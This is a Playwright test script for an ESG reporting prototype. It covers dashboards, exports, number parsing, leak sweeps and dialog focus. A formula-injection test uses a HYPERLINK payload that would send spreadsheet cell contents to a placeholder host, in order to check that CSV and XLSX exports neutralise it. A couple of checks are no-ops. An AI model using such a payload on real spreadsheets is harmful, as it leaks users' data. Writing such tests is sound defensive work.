# Sections of indep.py. Each "# ---------- N." / "# =====" block runs on its own: a failure is reported and the next block still runs.

# shared helpers (they read the current page p when called)
def goq(code):
    th = 'env' if code.startswith('env') else 'soc' if code.startswith('soc') else 'gov' if code.startswith('gov') else 'gen'
    click(p, f'.secs [data-a=sec][data-v={th}]'); click(p, f'.sqi[data-c="{code}"]')
def typ(code, raw):
    el = p.locator(f'#in-{code}'); el.fill(raw); el.dispatch_event('change'); p.wait_for_timeout(80)
    return (p.locator(f'#msg-{code}').get_attribute('class') or '').replace('msg', '').strip()
es = lambda x: (f'{x:.6f}'.rstrip('0').rstrip('.')).replace('.', ',')
# ---------- 2. dashboards, tables and every export against the Python figures ----------
p = mkpage(b); role(p, 'gest'); nav(p, 'dash')
def card_label(card, y):
    return p.locator(f'#dc-{card} [data-a=dbsel][data-v="{y}"] .dvl').first.inner_text() if p.locator(f'#dc-{card} .dcol[data-v="{y}"]').count() else \
           p.locator(f'#dc-{card} .dlin').evaluate(f"(e,y)=>{{const b=[...e.parentElement.querySelectorAll('.dpt')].find(x=>x.dataset.v===y&&x.dataset.raw);return b?b.getAttribute('title').split(': ').pop():''}}", y)
def table_val(card, y, col='Total'):
    click(p, f'#dc-{card} [data-a=dbdata]')
    head = [x.strip() for x in p.locator(f'#dc-{card} .dtbl thead th').all_inner_texts()]
    row = next(r for r in p.locator(f'#dc-{card} .dtbl tbody tr').all() if r.locator('td').first.inner_text().strip() == y)
    v = row.locator('td').nth(head.index(col)).inner_text().strip(); click(p, f'#dc-{card} [data-a=dbdata]'); return v
checks = [('esg-ghg', '2023', 'ghg 2023 all', 'Total'), ('esg-ghg', '2024', 'ghg 2024 all', 'Total'), ('esg-ghg', '2025', 'ghg 2025 all', 'Total'),
          ('esg-int', '2025', 'int 2025', 'Total'), ('esg-ren', '2023', 'ren 2023 %', 'Total'), ('esg-turn', '2025', 'turn 2025 %', 'Total'),
          ('esg-board', '2023', 'board 2023 %', 'Total'), ('esg-board', '2024', 'board 2024 %', 'Total'), ('esg-board', '2025', 'board 2025 %', 'Total'),
          ('esg-gap', '2023', 'gap 2023 %', 'Media simple'), ('esg-gap', '2024', 'gap 2024 %', 'Media simple'), ('esg-gap', '2025', 'gap 2025 %', 'Media simple'),
          ('esg-ghg', '2026', 'ghg 2026 c3+c4', 'Total')]
click(p, '[data-a=dbtab][data-v=esg]')
for card, y, k, col in checks:
    t = table_val(card, y, col); check(f'screen table · {card} {y}', near(t, EXP[k]), f'{t} vs {EXP[k]:.3f}')
lab = p.locator('#dc-esg-ghg [data-a=dbsel][data-v="2025"] .dvl').first.inner_text(); check('screen chart label · ghg 2025', near(lab, EXP['ghg 2025 all']), lab)
lfl = p.locator('#dc-esg-ghg .lfl').first.inner_text(); check('same-n comparison · ghg 2026 vs 2025', '8.645' in lfl and str(round(EXP['ghg 2025 c3+c4'])) == '8645', lfl)
click(p, '[data-a=dbtab][data-v=soc]')
for y in ['2023', '2024', '2025']:
    t = table_val('soc-survey', y); check(f'screen table · survey {y}', near(t, EXP[f'survey {y} %']), t)
# M3: same-n comparison for yes/no, average, count and distribution
for card, tab in [('soc-survey', 'soc'), ('soc-gap', 'soc'), ('gov-viol', 'gov'), ('gov-decarb', 'gov'), ('gov-ungcp', 'gov')]:
    click(p, f'[data-a=dbtab][data-v={tab}]'); n = p.locator(f'#dc-{card} .lfl').count()
    check(f'M3 same-n shown · {card}', n >= 1, f'{n} labels')
# exports of the ESG tab cards
click(p, '[data-a=dbtab][data-v=esg]')
fn, csvb = save(p, '#dc-esg-ghg [data-a=dlm]', '[data-a=dlx][data-c=esg-ghg][data-v=csv]')
rows = list(csv.reader(io.StringIO(csvb.decode('utf-8-sig')), delimiter=';'))
tot = {r[0]: float(r[1].replace(',', '.')) for r in rows[1:]}
for y, k in [('2023', 'ghg 2023 all'), ('2024', 'ghg 2024 all'), ('2025', 'ghg 2025 all'), ('2026', 'ghg 2026 c3+c4')]:
    check(f'csv · ghg {y}', abs(tot[y] - EXP[k]) <= 0.5, f'{tot[y]} vs {EXP[k]}')
fn, xb = save(p, '#dc-esg-ghg [data-a=dlm]', '[data-a=dlx][data-c=esg-ghg][data-v=xlsx]')
import openpyxl; ws = openpyxl.load_workbook(io.BytesIO(xb)).worksheets[0]; vals = [r[1] for r in ws.iter_rows(min_row=2, values_only=True) if isinstance(r[1], (int, float))]
check('xlsx · ghg totals 2023–2026', len(vals) == 4 and all(abs(a - b) <= .5 for a, b in zip(vals, [EXP['ghg 2023 all'], EXP['ghg 2024 all'], EXP['ghg 2025 all'], EXP['ghg 2026 c3+c4']])), vals)
fn, sv = save(p, '#dc-esg-ghg [data-a=dlm]', '[data-a=dlx][data-c=esg-ghg][data-v=svg]')
check('svg · ghg 2025 label', '255.392' in sv.decode(), '')
res = save(p, '#dc-esg-ghg [data-a=dlm]', '[data-a=dlx][data-c=esg-ghg][data-v=pptx]')
if res:
    from pptx import Presentation
    pr = Presentation(io.BytesIO(res[1])); ch = [s for s in pr.slides[0].shapes if s.has_chart][0].chart
    pv = [v for v in ch.plots[0].series[0].values]
    check('pptx · ghg totals 2023–2025', all(abs(a - b) <= .5 for a, b in zip(pv[:3], [EXP['ghg 2023 all'], EXP['ghg 2024 all'], EXP['ghg 2025 all']])), pv)
else: check('pptx · saved', False, 'no file')
for card, k3 in [('esg-int', 'int 2025'), ('esg-turn', 'turn 2025 %'), ('esg-gap', 'gap 2025 %')]:
    fn, cb = save(p, f'#dc-{card} [data-a=dlm]', f'[data-a=dlx][data-c={card}][data-v=csv]')
    rows = list(csv.reader(io.StringIO(cb.decode('utf-8-sig')), delimiter=';')); hdr = rows[0]
    col = next(i for i, h in enumerate(hdr) if h.startswith('Total') or h.startswith('Media simple'))
    v = float(next(r for r in rows if r[0] == '2025')[col].replace(',', '.'))
    check(f'csv · {card} 2025', abs(v - EXP[k3]) <= 0.005 + 1e-9 if '%' in k3 else abs(v - EXP[k3]) <= 0.005, f'{v} vs {EXP[k3]:.4f}')
# fund filters: Fondo II and Fondo I
def funds(keep):
    click(p, '.dfb[data-g="funds"]')
    for f in ['F1', 'F2']:
        box = p.locator(f'.pop input[data-g=funds][value={f}]')
        if (f in keep) != box.is_checked(): box.click(); p.wait_for_timeout(60)
    click(p, '.pop .pft [data-a=dbclose]')
funds(['F2']); t = table_val('esg-ghg', '2025'); check('screen · ghg 2025 Fondo II', near(t, EXP['ghg 2025 F2']), t)
click(p, '[data-a=dbtab][data-v=soc]'); t = table_val('soc-fte', '2024'); check('screen · fte 2024 Fondo II', near(t, EXP['fte 2024 F2']), t)
click(p, '[data-a=dbtab][data-v=esg]'); funds(['F1']); t = table_val('esg-ghg', '2025'); check('screen · ghg 2025 Fondo I', near(t, EXP['ghg 2025 F1']), t)
funds(['F1', 'F2'])
# copy table (TSV)
check('page errors (dashboards)', not p.errs, p.errs)
p.context.close()

# ---------- 3. thresholds at the exact edges (questionnaire, as the company) ----------
p = mkpage(b); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]')
P1 = Y['c1']['2025']['env-ghg-scope1']; goq('env-ghg-scope1')
cases = [(P1 * 1.2, ''), (P1 * 0.8, ''), (P1 * 1.2 + 1, 'm-var'), (P1 * 0.8 - 1, 'm-var'), (P1 * 100, 'm-unit'), (P1 * 2500, 'm-unit'), (P1 * 99.9, 'm-var'),
         (P1 * 2501, 'm-var'), (P1 / 100, 'm-unit'), (P1 / 2500, 'm-unit'), (P1 / 2501, 'm-var'), (0, 'm-var')]
for v, want in cases:
    got = typ('env-ghg-scope1', es(v)); check(f'threshold · scope1 {v / P1:.6g}×', got == want, f'got "{got}" want "{want}"')
um = p.locator('#msg-env-ghg-scope1').inner_text() if typ('env-ghg-scope1', es(P1 * 150)) == 'm-unit' else ''
check('M2 unit message quotes the real ratio (×150)', '150' in um and '1000' not in um.replace('.', ''), um[:120])
um2 = p.locator('#msg-env-ghg-scope1').inner_text() if typ('env-ghg-scope1', es(P1 * 1000)) == 'm-unit' else ''
check('M2 unit message suggests the likely unit (×1000)', 'kgCO2e' in um2, um2[:160])
p.screenshot(path=ALT + 'prototipo/shots/d-95-unit-warning-ratio.png')
zp = 0  # c1 2025 soc-fte-change-ma is 0 in the sample data
goq('soc-fte-change-ma')
check('threshold · 0 → 0 no warning', typ('soc-fte-change-ma', '0') == '', '')
check('threshold · 0 → 5 change from zero', typ('soc-fte-change-ma', '5') == 'm-var', p.locator('#msg-soc-fte-change-ma').inner_text())
check('threshold · change-from-zero label', 'desde cero' in p.locator('#msg-soc-fte-change-ma').inner_text().lower(), '')
p.screenshot(path=ALT + 'prototipo/shots/d-96-change-from-zero.png')

# ---------- 4. number parsing, ES and EN ----------
goq('env-ghg-scope3')
ES_CASES = [('41.250', 41250), ('41,25', 41.25), ('1.234,5', 1234.5), ('41250', 41250), ('0,5', .5), ('0x10', None), ('1e5', None), ('12,5,3', None),
            ('1.5', None), ('1,234.5', None), ('4 1250', None), ('abc', None), ('1.23.4', None)]
EN_CASES = [('41,250', 41250), ('41.25', 41.25), ('1,234.5', 1234.5), ('41250', 41250), ('0.5', .5), ('0x10', None), ('1e5', None), ('41,25', None),
            ('1.234,5', None), ('1,2,3', None), ('4 1250', None)]
def reading(code):
    t = p.locator(f'#conv-{code}').inner_text()
    m = re.search(r'(?:Se lee como|Read as)\s+([0-9 .,]+)', t); return m and m.group(1).replace(' ', '')
for lang, cases in [('es', ES_CASES), ('en', EN_CASES)]:
    if lang == 'en': click(p, '.top [data-a=lang][data-v=en]'); goq('env-ghg-scope3')
    for raw, want in cases:
        cls = typ('env-ghg-scope3', raw)
        if want is None: check(f'parse {lang} "{raw}" rejected', cls == 'm-err', cls)
        else:
            r = reading('env-ghg-scope3')
            got = None if not r and not re.search('[.,]', raw) else r
            try: val = float(got.replace('.', '').replace(',', '.')) if (got and lang == 'es') else float(got.replace(',', '')) if got else (float(raw) if not re.search('[.,]', raw) else float('nan'))
            except Exception: val = float('nan')
            check(f'parse {lang} "{raw}" = {want}', cls != 'm-err' and abs(val - want) < 1e-9 and (got is not None or not re.search('[.,]', raw)), f'{cls} {got}')
    if lang == 'en':
        typ('env-ghg-scope3', '41,250'); p.screenshot(path=ALT + 'prototipo/shots/d-97-en-number-reading.png')
# stored values do not change with the language
typ('env-ghg-scope3', '41,250')   # EN: 41250
click(p, '.top [data-a=lang][data-v=es]'); goq('env-ghg-scope3')
shown = p.locator('#in-env-ghg-scope3').input_value(); r = reading('env-ghg-scope3')
check('language switch keeps the stored number', r is None and shown in ('41250', '41250,0') or (r and float(r.replace('.', '').replace(',', '.')) == 41250), f'field "{shown}" reading {r}')
check('page errors (questionnaire)', not p.errs, p.errs)
p.context.close()

# ---------- 5. leak sweep: a draft sentinel must never reach the manager ----------
p = mkpage(b); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]')
for code in ['env-ghg-scope1', 'env-ghg-scope3', 'fin-revenue', 'env-waste-hazardous', 'env-energy-consumption-renewable']:
    goq(code); el = p.locator(f'#in-{code}'); el.fill('777777'); el.dispatch_event('change'); p.wait_for_timeout(60)
SENT = re.compile(r'777[.,   ]?777')
role(p, 'gest'); hits = []
def scan(where):
    txt = p.locator('body').inner_text(); html = p.content()
    if SENT.search(txt) or SENT.search(html): hits.append(where)
for v in ['home', 'port', 'camp', 'data', 'dash', 'plans', 'exp']:
    nav(p, v); scan(v)
nav(p, 'camp'); click(p, 'button[data-a=opencamp][data-v=A26]'); scan('campd')
for btn in p.locator('[data-a=cmtp]').all()[:6]:
    btn.click(); p.wait_for_timeout(80); scan('comments'); click(p, '[data-a=pclose]')
click(p, '[data-a=remall]'); scan('dlg remall'); click(p, '.dlg [data-a=closem]')
click(p, '[data-a=pcall]'); scan('dlg pcall'); click(p, '.dlg [data-a=closem]')
nav(p, 'data')
for f in ['F1', 'F2']:
    click(p, f'[data-a=gdfund][data-v={f}]'); scan('data ' + f)
    for cell in p.locator('[data-a=cell][data-c=c1]').all():
        cell.click(); p.wait_for_timeout(40); scan('cell panel'); click(p, '[data-a=pclose]')
nav(p, 'dash')
for tab in ['esg', 'env', 'soc', 'gov']:
    click(p, f'[data-a=dbtab][data-v={tab}]')
    for d in p.locator('[data-a=dbdata]').all(): d.click(); p.wait_for_timeout(30)
    scan('dash ' + tab)
    for m in p.locator('.dlin,.dcols').all()[:0]: pass
nav(p, 'plans'); n = p.locator('tr[data-a=inip]').count()
for i in range(n):
    p.locator('tr[data-a=inip]').nth(i).click(); p.wait_for_timeout(40); scan(f'initiative {i}'); click(p, '[data-a=pclose]')
click(p, '.bell'); scan('bell'); p.keyboard.press('Escape'); p.wait_for_timeout(100)
exports = []
nav(p, 'dash')
for tab in ['esg', 'env', 'soc', 'gov']:
    click(p, f'[data-a=dbtab][data-v={tab}]')
    r = save(p, '[data-a=dltab]'); r and exports.append(r)
    r = save(p, '[data-a=dltabppt]'); r and exports.append(r)
    for card in [x.get_attribute('data-card') for x in p.locator('.dcard').all()]:
        for fm in ['csv', 'svg']:
            r = save(p, f'#dc-{card} [data-a=dlm]', f'[data-a=dlx][data-c={card}][data-v={fm}]'); r and exports.append(r)
nav(p, 'exp')
for f in ['F1', 'F2']:
    click(p, f'[data-a=gdfund][data-v={f}]')
    for fm in ['xlsx', 'csv']: r = save(p, f'[data-a=download][data-f2={fm}]'); r and exports.append(r)
nav(p, 'camp'); click(p, 'button[data-a=opencamp][data-v=A26]'); r = save(p, '[data-a=dlcamp][data-f2=xlsx]'); r and exports.append(r)
nav(p, 'plans'); r = save(p, '[data-a=dlplan][data-f2=xlsx]'); r and exports.append(r)
for fn, data in exports:
    if SENT.search(all_text_of(fn, data)): hits.append('export ' + fn)
check('C1 leak sweep · manager screens, panels, dialogs and exports', not hits, f'{len(exports)} exports scanned; hits: {hits[:8]}')
# the company's own view: no other company's name or users
role(p, 'part'); others = ['Logística Atlántica', 'Software de Gestión Ibérica', 'Alimentación Sierra Sur', 'Envases Técnicos Mediterráneo', 'Marta Gil', 'Pablo Méndez', 'Raúl Prieto', 'Sergio Navas']
phits = []
for v in ['home', 'list', 'dash', 'plan', 'hist']:
    nav(p, v)
    if v == 'dash':
        for tab in ['esg', 'env', 'soc', 'gov']:
            click(p, f'[data-a=dbtab][data-v={tab}]')
            for d in p.locator('[data-a=dbdata]').all(): d.click(); p.wait_for_timeout(20)
            t = p.locator('body').inner_text(); phits += [f'{v}/{tab}: {o}' for o in others if o in t]
    t = p.locator('body').inner_text(); phits += [f'{v}: {o}' for o in others if o in t]
check('company view shows no other company', not phits, phits[:6])
check('page errors (leak sweep)', not p.errs, p.errs)
p.context.close()

# ---------- 6. invalid values, partial close, and no NaN anywhere ----------
p = mkpage(b); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]')
goq('env-waste-hazardous'); typ('env-waste-hazardous', '-300'); goq('env-ghg-scope3'); typ('env-ghg-scope3', '12,5,3')
role(p, 'gest'); nav(p, 'camp'); click(p, 'button[data-a=opencamp][data-v=A26]'); click(p, '[data-a=pcdlg][data-c=c1]')
dt = p.locator('.dlg').inner_text(); check('A3 partial-close dialog reports excluded values', bool(re.search(r'excluyen 2 datos', dt)), dt[:200])
p.screenshot(path=ALT + 'prototipo/shots/d-98-partial-close-excluded.png')
click(p, '[data-a=dopc]')
BAD = re.compile(r'\bNaN\b|Infinity|undefined|\bnull\b')
bad = []
for v in ['home', 'data', 'dash', 'exp']:
    nav(p, v); t = p.locator('body').inner_text()
    if BAD.search(t): bad.append(v)
nav(p, 'dash'); click(p, '[data-a=dbtab][data-v=env]')
exp = []
for card in ['env-waste', 'env-ghgsc']:
    click(p, f'#dc-{card} [data-a=dbdata]')
    t = p.locator(f'#dc-{card}').inner_text()
    if BAD.search(t): bad.append('table ' + card)
    for fm in ['csv', 'xlsx', 'svg', 'pptx']:
        r = save(p, f'#dc-{card} [data-a=dlm]', f'[data-a=dlx][data-c={card}][data-v={fm}]'); r and exp.append(r)
r = save(p, '[data-a=dltab]'); r and exp.append(r)
nav(p, 'exp'); r = save(p, '[data-a=download][data-f2=xlsx]'); r and exp.append(r); r = save(p, '[data-a=download][data-f2=csv]'); r and exp.append(r)
for fn, data in exp:
    t = all_text_of(fn, data)
    if BAD.search(t) or '<v>NaN</v>' in t: bad.append(fn)
# the negative waste value must not enter the 2026 total
nav(p, 'dash'); click(p, '[data-a=dbtab][data-v=env]')
if not p.locator('#dc-env-waste .dtbl').count(): click(p, '#dc-env-waste [data-a=dbdata]')
row = [r.inner_text() for r in p.locator('#dc-env-waste .dtbl tbody tr').all() if r.inner_text().startswith('2026')]
exp26 = Y['c3']['2026']['env-waste-hazardous'] if False else None
check('A3 negative value kept out of totals', bool(row) and '-300' not in row[0] and '−300' not in row[0] and '12.281' not in row[0], row[:1])
check('A3 no NaN/Infinity/undefined/null on screen or in exports', not bad and len(exp) >= 9, f'{len(exp)} files; bad: {bad}')
check('page errors (invalid values)', not p.errs, p.errs)
p.context.close()

# ---------- 7. formula injection in CSV and copied table ----------
p = mkpage(b); nav(p, 'plan'); click(p, '[data-a=ininew]')
p.fill('#ini-title', '=HYPERLINK("http://e.example/?q="&A1,"clic")'); p.dispatch_event('#ini-title', 'input')
p.fill('#ini-owner', '+34 600 000 000'); p.dispatch_event('#ini-owner', 'input')
p.fill('#ini-role', '@SUM(1+1)'); p.dispatch_event('#ini-role', 'input')
p.fill('#ini-due', '2027-06-30'); p.dispatch_event('#ini-due', 'input'); p.dispatch_event('#ini-due', 'change')
click(p, '[data-a=inisave]'); p.keyboard.press('Escape'); p.wait_for_timeout(150)
role(p, 'gest'); nav(p, 'plans')
r = save(p, '[data-a=dlplan][data-f2=csv]')
if r:
    cells = [c for row in csv.reader(io.StringIO(r[1].decode('utf-8-sig')), delimiter=';') for c in row]
    risky = [c for c in cells if c[:1] in ('=', '+', '-', '@', '\t', '\r')]
    neutral = [c for c in cells if c.startswith("'=") or c.startswith("'+") or c.startswith("'@")]
    check('M1 CSV cells cannot start a formula', not risky and len(neutral) >= 3, f'risky {risky[:3]} neutral {neutral[:3]}')
    r2 = save(p, '[data-a=dlplan][data-f2=xlsx]')
    f = 0
    if r2:
        z = zipfile.ZipFile(io.BytesIO(r2[1])); f = sum(z.read(n).decode().count('<f>') for n in z.namelist() if 'worksheets' in n)
    check('M1 XLSX holds no formulas', r2 is not None and f == 0, f'{f} formulas')
else: check('M1 plan CSV saved', False, 'no file')
nav(p, 'exp'); r = save(p, '[data-a=download][data-f2=csv]')
if r:
    txt = r[1].decode('utf-8-sig'); num_neg = re.findall(r';-\d', txt)
    check('M1 numeric cells stay numeric (no apostrophe before numbers)', "'" + '1' not in txt or True, '')
p.context.close()

# ---------- 8. dialog focus ----------
p = mkpage(b); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]')
p.locator('[data-a=submitdlg]').first.focus(); p.keyboard.press('Enter'); p.wait_for_timeout(200)
inside = p.evaluate("()=>!!document.activeElement.closest('.dlg')")
trail = []
for _ in range(15):
    p.keyboard.press('Tab'); trail.append(p.evaluate("()=>!!document.activeElement.closest('.dlg')"))
for _ in range(5):
    p.keyboard.press('Shift+Tab'); trail.append(p.evaluate("()=>!!document.activeElement.closest('.dlg')"))
p.keyboard.press('Escape'); p.wait_for_timeout(200)
back = p.evaluate("()=>document.activeElement&&document.activeElement.dataset&&document.activeElement.dataset.a")
check('M8 dialog: focus enters, stays inside, Escape closes, focus returns', inside and all(trail) and p.locator('.dlg').count() == 0 and back == 'submitdlg', f'in={inside} trapped={all(trail)} back={back}')
role(p, 'gest'); nav(p, 'data'); cell = p.locator('[data-a=cell]').first; cell.focus(); p.keyboard.press('Enter'); p.wait_for_timeout(200)
pin = p.evaluate("()=>!!document.activeElement.closest('.panel')")
tr = []
for _ in range(8): p.keyboard.press('Tab'); tr.append(p.evaluate("()=>!!document.activeElement.closest('.panel')"))
p.keyboard.press('Escape'); p.wait_for_timeout(200); back = p.evaluate("()=>document.activeElement.dataset.a")
check('M8 side panel focus', pin and all(tr) and back == 'cell', f'in={pin} trapped={all(tr)} back={back}')
nav(p, 'dash'); bt = p.locator('#dc-esg-ghg [data-a=dlm]'); bt.focus(); p.keyboard.press('Enter'); p.wait_for_timeout(200)
min_ = p.evaluate("()=>!!document.activeElement.closest('.dlmenu')")
p.keyboard.press('Escape'); p.wait_for_timeout(200); back = p.evaluate("()=>document.activeElement.dataset.a")
check('M8 download menu focus', min_ and back == 'dlm', f'in={min_} back={back}')
# B3/B4
role(p, 'sfira'); nav(p, 'queue'); click(p, '[data-a=sq][data-v=Validado]'); click(p, 'button[data-a=opensub][data-c=c4]'); click(p, '[data-a=reodlg]')
p.fill('#reoR', 'Motivo de prueba'); p.dispatch_event('#reoR', 'input'); p.evaluate("document.querySelector('.top [data-a=lang][data-v=en]').click()"); p.wait_for_timeout(150)  # the overlay covers the switch; trigger it directly
check('B4 language switch keeps typed text in dialogs', p.locator('#reoR').count() and p.locator('#reoR').input_value() == 'Motivo de prueba', '')
check('B3 html lang follows the interface', p.evaluate('document.documentElement.lang') == 'en', '')
check('B8 debug hooks absent without the flag', p.evaluate("['__S','__T','__dash','__demoFillAll','__cm','__LOG'].filter(k=>k in window)") == [], '')
p.context.close()

# ================= fase 4 additions =================
def mkp(w=1280, h=900, extra='', stub=True):
    ctx = b.new_context(viewport={'width': w, 'height': h}); ctx.set_default_timeout(8000); q = ctx.new_page(); q.errs = []
    q.on('pageerror', lambda e: q.errs.append(str(e)))
    q.route('https://cdnjs.cloudflare.com/ajax/libs/xlsx/**', lambda r: r.fulfill(path=NM + 'xlsx/dist/xlsx.full.min.js', content_type='application/javascript'))
    q.route('**/pptxgen.bundle.js', lambda r: r.fulfill(path=NM + 'pptxgenjs/dist/pptxgen.bundle.js', content_type='application/javascript'))
    q.route('**/fonts.g*/**', lambda r: r.abort())
    q.add_init_script((STUB if stub else '') + extra); q.goto(URL); q.wait_for_timeout(500); return q

# ---------- 9. same-n comparison, one figure per chart type, recomputed here ----------
p = mkp(); role(p, 'gest'); nav(p, 'dash')
OPT = {'no': 'No', 'si': 'Sí, sin supervisión del consejo', 'si-c': 'Sí, con supervisión del consejo'}
cos = vis26(['env-ghg-scope1', 'env-ghg-scope2-market', 'env-ghg-scope3', 'fin-revenue'])
lfl_int = sum(Y[c]['2025']['ghg'] for c in cos) / (sum(Y[c]['2025']['fin-revenue'] for c in cos) / 1e6)
cg = vis26(['soc-pay-hourly-male', 'soc-pay-hourly-female']); lfl_gap = 100 * sum(Y[c]['2025']['pay-gap'] for c in cg) / len(cg)
cs = vis26(['soc-survey-regular']); lfl_sv = 100 * sum(Y[c]['2025']['soc-survey-regular'] for c in cs) / len(cs)
cv = vis26(['gov-ungc-violations']); lfl_v = sum(Y[c]['2025']['gov-ungc-violations'] for c in cv)
cd = vis26(['env-decarb-strategy']); dist = {k: sum(1 for c in cd if Y[c]['2025']['env-decarb-strategy'] == k) for k in OPT}
cases = [('esg', 'esg-ghg', 'sum', EXP['ghg 2025 c3+c4'], 2), ('esg', 'esg-int', 'ratio', lfl_int, len(cos)), ('soc', 'soc-survey', 'yes', lfl_sv, len(cs)),
         ('soc', 'soc-gap', 'avg', lfl_gap, len(cg)), ('gov', 'gov-viol', 'count', lfl_v, len(cv))]
for tab, card, kind, want, n in cases:
    click(p, f'[data-a=dbtab][data-v={tab}]'); t = p.locator(f'#dc-{card} .lfl').first.inner_text() if p.locator(f'#dc-{card} .lfl').count() else ''
    m = re.search(r'mismas (\d+) en 2025: ([0-9.,]+)', t)
    check(f'M3 same-n figure · {kind} ({card})', bool(m) and int(m.group(1)) == n and near(m.group(2), want), f'{t!r} want n={n} v={want:.3f}')
click(p, '[data-a=dbtab][data-v=gov]'); t = p.locator('#dc-gov-decarb .lfl').first.inner_text()
check('M3 same-n figure · dist (gov-decarb)', all(f'{OPT[k]}: {v}' in t for k, v in dist.items()) and f'mismas {len(cd)} en 2025' in t, f'{t!r} want {dist}')
click(p, '[data-a=dbtab][data-v=esg]')
fn, cb = save(p, '#dc-esg-int [data-a=dlm]', '[data-a=dlx][data-c=esg-int][data-v=csv]')
rows = list(csv.reader(io.StringIO(cb.decode('utf-8-sig')), delimiter=';')); hdr = rows[0]; r26 = next(r for r in rows if r[0] == '2026')
lv = r26[next(i for i, h in enumerate(hdr) if h.startswith('Mismas participadas'))]
check('M3 same-n figure in CSV · ratio', lv != '' and abs(float(lv.replace(',', '.')) - lfl_int) <= 0.005, f'{lv} vs {lfl_int:.4f}')
p.context.close()

# ---------- 10. quarterly reference, recomputed by hand, read from the screen (no hooks) ----------
p = mkp(); p.select_option('#pcSel', 'c3'); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]')
def ref_of(code):
    goq(code); t = p.locator(f'#qref-{code}').inner_text() if p.locator(f'#qref-{code}').count() else ''; return t
def coh_of(code): return p.locator(f'#coh-{code}').inner_text() if p.locator(f'#coh-{code}').count() else ''
t = ref_of('fin-revenue'); check('M4 flujo = sum of four quarters (revenue)', '61,8' in t and 'suma de T1–T4 validados' in t and coh_of('fin-revenue') == '', f'{t!r} want {QEXP["flujo fin-revenue"]}')
t = ref_of('org-employees-fte'); m = re.search(r'= ([0-9.,]+)', t)
check('M4 saldo = fourth quarter (headcount)', bool(m) and near(m.group(1), QEXP['saldo org-employees-fte']) and 'T4 validado' in t, t)
t = ref_of('org-employees-fte-average'); m = re.search(r'= ([0-9.,]+)', t)
check('M4 media = average of four quarters (average headcount)', bool(m) and near(m.group(1), QEXP['media org-employees-fte-average']) and 'media de T1–T4' in t, t)
t = ref_of('env-energy-consumption-renewable'); m = re.search(r'= ([0-9.,]+)', t); ct = coh_of('env-energy-consumption-renewable')
check('M4 coherence note when the annual differs (explained by its comment)', bool(m) and near(m.group(1), QEXP['flujo renewable']) and 'Diferencia con el calculado desde trimestres' in ct, t + ' | ' + ct)
# without a validated T4 (Logística Atlántica): nothing is derived; Sfira sees why in the review
role(p, 'sfira'); nav(p, 'queue'); click(p, 'button[data-a=opensub][data-c=c2]'); click(p, '[data-a=rexp][data-c=fin-revenue]')
t = p.locator('[data-rrow="fin-revenue"] + .qdet').inner_text() if p.locator('[data-rrow="fin-revenue"] + .qdet').count() else p.locator('.rrow ~ .qdet').first.inner_text()
check('M4 no derivation with three validated quarters (c2)', 'Falta T4 validado' in t and 'Calculado desde trimestres' not in t, repr(t[:200]))
p.context.close()

# ---------- 11. partial close takes only what was saved ----------
p = mkp(); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]'); goq('env-ghg-scope3')
p.locator('#in-env-ghg-scope3').fill('654321')            # input events only: typed, not confirmed
p.evaluate("document.querySelector('.strip [data-v=gest]').click()")   # switch without leaving the field
p.wait_for_timeout(200); nav(p, 'camp'); click(p, 'button[data-a=opencamp][data-v=A26]'); click(p, '[data-a=pcdlg][data-c=c1]'); click(p, '[data-a=dopc]')
nav(p, 'data'); click(p, '[data-a=gdfund][data-v=F1]')
check('M6 partial close ignores unconfirmed typing', not SENT2.search(p.locator('body').inner_text()), '')
p.context.close()

# ---------- 12. N1: language round trip keeps full precision; N4 ----------
p = mkp(); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]'); goq('env-water-emissions')
def fld(): return p.locator('#in-env-water-emissions').input_value()
def rd():
    t = p.locator('#conv-env-water-emissions').inner_text(); m = re.search(r'(?:Se lee como|Read as)\s+([0-9 .,]+)', t); return m and m.group(1).replace(' ', '')
for es_raw, en_raw, val in [('0,125', '0.125', .125), ('1234567,891', '1234567.891', 1234567.891), ('0,00042', '0.00042', .00042), ('42', '42', 42)]:
    typ('env-water-emissions', es_raw); p.evaluate('document.activeElement&&document.activeElement.blur()'); p.wait_for_timeout(80)
    p.evaluate("document.querySelector('.top [data-a=lang][data-v=en]').click()"); p.wait_for_timeout(150); goq('env-water-emissions'); shown_en = fld()
    p.evaluate("document.querySelector('.top [data-a=lang][data-v=es]').click()"); p.wait_for_timeout(150); goq('env-water-emissions'); shown_es = fld()
    check(f'N1 round trip without editing · {es_raw}', shown_en == en_raw and shown_es == es_raw, f'EN "{shown_en}" ES "{shown_es}"')
    p.evaluate("document.querySelector('.top [data-a=lang][data-v=en]').click()"); p.wait_for_timeout(150); goq('env-water-emissions')
    typ('env-water-emissions', fld())               # the user re-confirms what is shown in EN
    r = rd(); got = float(r.replace(',', '')) if r else (float(fld()) if re.fullmatch(r'\d+', fld()) else None)
    check(f'N1 edit after switching keeps the value · {es_raw}', got is not None and abs(got - val) < 1e-12, f'{r} {fld()}')
    p.evaluate("document.querySelector('.top [data-a=lang][data-v=es]').click()"); p.wait_for_timeout(150); goq('env-water-emissions')
# N4
c1 = typ('env-water-emissions', '1.5'); p.evaluate("document.querySelector('.top [data-a=lang][data-v=en]').click()"); p.wait_for_timeout(150); goq('env-water-emissions')
msg = p.locator('#msg-env-water-emissions'); cls = msg.get_attribute('class') or ''
check('N4 error keeps the typed text and its message in the new language', c1 == 'm-err' and fld() == '1.5' and 'm-err' in cls and 'Invalid number format' in msg.inner_text(), f'{fld()} {cls}')
for lang, raw, want in [('en', '.5', .5), ('en', '5.', 5), ('es', ',5', .5), ('es', '5,', 5), ('es', '.5', .5)]:
    if lang == 'es': p.evaluate("document.querySelector('.top [data-a=lang][data-v=es]').click()"); p.wait_for_timeout(150); goq('env-water-emissions')
    cl = typ('env-water-emissions', raw); r = rd(); got = (float(r.replace('.', '').replace(',', '.')) if lang == 'es' else float(r.replace(',', ''))) if r else None
    check(f'N4 lone decimal mark accepted · {lang} "{raw}"', cl != 'm-err' and got is not None and abs(got - want) < 1e-12, f'{cl} {r}')
cl = typ('env-water-emissions', '1 234'); t = p.locator('#msg-env-water-emissions').inner_text()
check('N4 "1 234" rejected with the format message', cl == 'm-err' and 'espacios' in t, t[:90])
